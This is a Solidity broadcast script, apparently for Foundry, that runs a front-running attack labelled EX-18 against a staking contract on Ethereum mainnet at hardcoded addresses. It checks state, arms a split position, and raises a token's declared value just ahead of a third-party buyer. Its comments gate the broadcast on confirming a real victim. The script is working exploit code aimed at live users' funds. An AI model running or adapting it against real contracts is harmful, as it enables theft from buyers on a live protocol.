// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {IERC20R, IAppStakingR} from "../src/RezerveFrontRunExecutor.sol";

interface Vm {
    function envOr(string calldata, uint256) external returns (uint256);
    function envOr(string calldata, address) external returns (address);
    function envString(string calldata) external returns (string memory);
    function addr(uint256) external returns (address);
    function startBroadcast(uint256) external;
    function startBroadcast(address) external;
    function stopBroadcast() external;
}

interface IAuthorityView {
    function underEmergencyPause() external view returns (bool);
}

/// @notice Ethereum mainnet (chain 1) broadcast script for EX-18.
///         MODE=preflight (default): read-only state check, no state changes.
///         MODE=arm: create/split/inflate a position (requires RZR and sender).
///         MODE=inflate: front-run increaseAmount(TOKEN_ID,0,delta) on an owned token.
///         The NO-GO blocker is a genuine third-party buyer; run.sh requires
///         VICTIM_CONFIRMED=YES plus CONFIRM_BROADCAST=YES before any broadcast.
contract RezerveFrontRunScript {
    Vm internal constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address internal constant RZR = 0xb4444468e444f89e1c2CAc2F1D3ee7e336cBD1f5;
    address internal constant APP_STAKING = 0xcD43c9c6ECCA33a0C3EF6E509f7559c5C5e46399;
    address internal constant AUTHORITY = 0x43A38A7Ba3417D675b7a78BF026A9cf6fA45417D;
    address internal constant BURNER = 0xc09efF55A915188A848aa8316Be36B5eF1096eE7;

    event Preflight(uint256 blockNumber, uint256 totalStaked, uint256 lastId, bool emergencyPause, uint256 resellFee);
    event ArmResult(address indexed owner, uint256 tokenId, uint256 newTokenId, uint256 amount, uint256 declaredValue, uint256 splitRatio);
    event InflateResult(address indexed owner, uint256 tokenId, uint256 positionAmount, uint256 oldDeclared, uint256 newDeclared);

    function run() external {
        require(block.chainid == 1, "wrong chain: expect 1");
        require(bytes(vm.envString("RPC_URL")).length > 0, "RPC_URL unset");

        string memory mode = vm.envString("MODE");
        bool paused = IAuthorityView(AUTHORITY).underEmergencyPause();
        (uint256 totalStaked, uint256 lastId, uint256 resellFee) = _state();

        emit Preflight(block.number, totalStaked, lastId, paused, resellFee);
        require(!paused, "PAUSED");

        if (_eq(mode, "preflight")) return;

        uint256 pk = vm.envOr("PRIVATE_KEY", uint256(0));
        address sender = pk != 0 ? vm.addr(pk) : vm.envOr("SENDER_ADDRESS", address(0));
        require(sender != address(0), "sender required");

        if (_eq(mode, "arm")) {
            uint256 amount = vm.envOr("AMOUNT_RZR", uint256(1000e18));
            uint256 declaredValue = vm.envOr("DECLARED_VALUE_WEI", uint256(1300e18));
            uint256 splitRatio = vm.envOr("SPLIT_RATIO_WEI", uint256(0.99e18));
            require(amount > 0 && declaredValue > 0 && splitRatio > 0 && splitRatio < 1e18, "bad params");
            require(IERC20R(RZR).balanceOf(sender) >= amount, "insufficient RZR");

            if (pk != 0) vm.startBroadcast(pk); else vm.startBroadcast(sender);
            IERC20R(RZR).approve(APP_STAKING, type(uint256).max);
            (uint256 tokenId, uint256 taxPaid) = IAppStakingR(APP_STAKING).createPosition(sender, amount, declaredValue, 0);
            uint256 newTokenId = IAppStakingR(APP_STAKING).splitPosition(tokenId, splitRatio, sender);
            IAppStakingR.Position memory smallPos = IAppStakingR(APP_STAKING).positions(tokenId);
            require(declaredValue > smallPos.declaredValue, "no declared restore");
            IAppStakingR(APP_STAKING).increaseAmount(tokenId, 0, declaredValue - smallPos.declaredValue);
            vm.stopBroadcast();
            emit ArmResult(sender, tokenId, newTokenId, amount, declaredValue, splitRatio);
            taxPaid; // silence warning
        } else if (_eq(mode, "inflate")) {
            uint256 tokenId = vm.envOr("TOKEN_ID", uint256(0));
            uint256 target = vm.envOr("TARGET_DECLARED_VALUE_WEI", uint256(1300e18));
            require(tokenId > 0, "TOKEN_ID required");
            require(IAppStakingR(APP_STAKING).ownerOf(tokenId) == sender, "not token owner");
            IAppStakingR.Position memory p = IAppStakingR(APP_STAKING).positions(tokenId);
            require(p.withdrawCooldownEnd == 0, "position in cooldown");
            require(target > p.declaredValue, "target <= current declaredValue");

            if (pk != 0) vm.startBroadcast(pk); else vm.startBroadcast(sender);
            IAppStakingR(APP_STAKING).increaseAmount(tokenId, 0, target - p.declaredValue);
            vm.stopBroadcast();
            emit InflateResult(sender, tokenId, p.amount, p.declaredValue, target);
        } else {
            revert("unknown MODE (use preflight|arm|inflate)");
        }
    }

    function _state() internal view returns (uint256 totalStaked, uint256 lastId, uint256 resellFee) {
        totalStaked = IAppStakingR(APP_STAKING).totalStaked();
        lastId = IAppStakingR(APP_STAKING).lastId();
        (, resellFee,,,,,) = _variables();
    }

    function _variables() internal view returns (uint256,uint256,uint256,uint256,uint256,uint256,uint256) {
        (bool ok, bytes memory ret) = APP_STAKING.staticcall(abi.encodeWithSignature("variables()"));
        require(ok, "variables() failed");
        return abi.decode(ret, (uint256,uint256,uint256,uint256,uint256,uint256,uint256));
    }

    function _eq(string memory a, string memory b) internal pure returns (bool) {
        return keccak256(bytes(a)) == keccak256(bytes(b));
    }
}
